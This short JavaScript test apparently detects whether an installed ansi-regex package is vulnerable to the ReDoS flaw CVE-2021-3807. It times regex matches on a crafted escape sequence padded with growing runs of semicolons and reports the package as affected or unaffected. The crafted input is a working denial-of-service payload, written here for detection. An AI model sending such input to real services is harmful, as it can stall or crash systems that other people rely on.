// Quadratic time in ansi-regex on an unfinished escape code (CVE-2021-3807).
// whichver: package = npm:ansi-regex
// whichver: advisory = GHSA-93q8-gq69-wqmw
// whichver: timeout = 60s

var ansiRegex = require('ansi-regex');
ansiRegex = ansiRegex.default || ansiRegex;

function ms(text) {
  var re = typeof ansiRegex === 'function' ? ansiRegex() : ansiRegex;
  var t = Date.now();
  re.test(text);
  return Date.now() - t;
}

// Grows until it is slow, so that a slow machine does not wait for minutes.
for (var n = 5000; n <= 160000; n *= 2) {
  var t = ms('\u001B[' + Array(n).join(';'));
  if (t > 1000) {
    console.log('whichver: affected ' + n + ' semicolons take ' + t + ' ms');
    process.exit();
  }
}
console.log('whichver: unaffected');
